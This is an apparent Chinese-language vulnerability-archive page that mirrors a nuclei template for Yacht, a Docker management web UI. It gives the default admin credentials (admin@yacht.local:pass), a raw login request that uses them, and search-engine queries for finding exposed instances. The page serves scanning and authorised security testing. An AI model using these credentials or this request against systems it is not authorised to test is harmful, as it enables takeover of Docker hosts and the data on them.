---
title: 'yacht-default-login: Yacht - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yachtdesktoplogin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yacht/yacht-default-login.yaml
biupoc_url: https://poc.biu.life/ti/SiEZCXage2d-IQSbw-zOyc_3P0I0lo6WpT_VT3xR7c0xw__RMvp2NSbsRoCBKgOm-BH8jSFc9GnG
references:
- https://pentest-tools.com/vulnerabilities-exploits/yacht-default-login_27058
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/yacht/yacht-default-login.yaml
- https://www.reddit.com/r/selfhosted/comments/yrdiyg/cant_login_to_yacht/
- https://github.com/SelfhostedPro/yacht_fastapi
- https://docs.digitalocean.com/products/marketplace/catalog/yacht/
- https://dev.yacht.sh/docs/Installation/Install/
- https://github.com/OpenMediaVault-Plugin-Developers/openmediavault-omvextrasorg/issues/72
- https://docs.saltbox.dev/sandbox/apps/yacht/
- https://www.linode.com/docs/marketplace-docs/guides/yacht/
- https://dannyda.com/2020/10/07/what-is-the-default-port-and-login-username-password-for-selfhostedpro-yacht-docker-image-how-to-change-password-username-for-yacht/
- https://wiki.opensourceisawesome.com/books/docker-management/page/yacht-a-webui-for-docker-management
- https://hub.docker.com/r/selfhostedpro/yacht
- https://mariushosting.com/how-to-install-yacht-on-your-synology-nas/
- https://adamtheautomator.com/yacht-docker/
---

# yacht-default-login: Yacht - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SiEZCXage2d-IQSbw-zOyc_3P0I0lo6WpT_VT3xR7c0xw__RMvp2NSbsRoCBKgOm-BH8jSFc9GnG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yachtdesktoplogin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yacht is a web interface for managing Docker containers. This template detects instances with default admin credentials (admin@yacht.local:pass), which could allow unauthorized access to the Docker environment, potentially leading to container manipulation, data exposure, or even host system compromise.

## PoC

```yaml
id: yacht-default-login

info:
  name: Yacht - Default Login
  author: Fur1na
  severity: high
  description: |
    Yacht is a web interface for managing Docker containers. This template detects instances with default admin credentials (admin@yacht.local:pass), which could allow unauthorized access to the Docker environment, potentially leading to container manipulation, data exposure, or even host system compromise.
  reference:
    - https://github.com/SelfhostedPro/Yacht
    - https://dev.yacht.sh/docs/Installation/Getting_Started
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="Yacht"
    zoomeye-query: app="Yacht"
  tags: default-login,yacht,misconfig,vuln

variables:
  username: "admin@yacht.local"
  password: "pass"

http:
  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username": "{{username}}", "password": "{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"access_token":'
          - ':"successful"'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bda3f83d4dcc87185c5832c619a7f6e6d5e6c7e8e5d4a72f5e3b58f34e2977d20220123e2a0f81f30e19e5588dfbc4ca51d8094eb2fa830fb13b4923bf47ef9cb5ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yacht-default-login-yacht-default-login.yaml`](../../pocs/2025/2025_yacht-default-login-yacht-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/yacht/yacht-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/yacht-default-login_27058
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/yacht/yacht-default-login.yaml
- https://www.reddit.com/r/selfhosted/comments/yrdiyg/cant_login_to_yacht/
- https://github.com/SelfhostedPro/yacht_fastapi
- https://docs.digitalocean.com/products/marketplace/catalog/yacht/
- https://dev.yacht.sh/docs/Installation/Install/
- https://github.com/OpenMediaVault-Plugin-Developers/openmediavault-omvextrasorg/issues/72
- https://docs.saltbox.dev/sandbox/apps/yacht/
- https://www.linode.com/docs/marketplace-docs/guides/yacht/
- https://dannyda.com/2020/10/07/what-is-the-default-port-and-login-username-password-for-selfhostedpro-yacht-docker-image-how-to-change-password-username-for-yacht/
- https://wiki.opensourceisawesome.com/books/docker-management/page/yacht-a-webui-for-docker-management
- https://hub.docker.com/r/selfhostedpro/yacht
- https://mariushosting.com/how-to-install-yacht-on-your-synology-nas/
- https://adamtheautomator.com/yacht-docker/
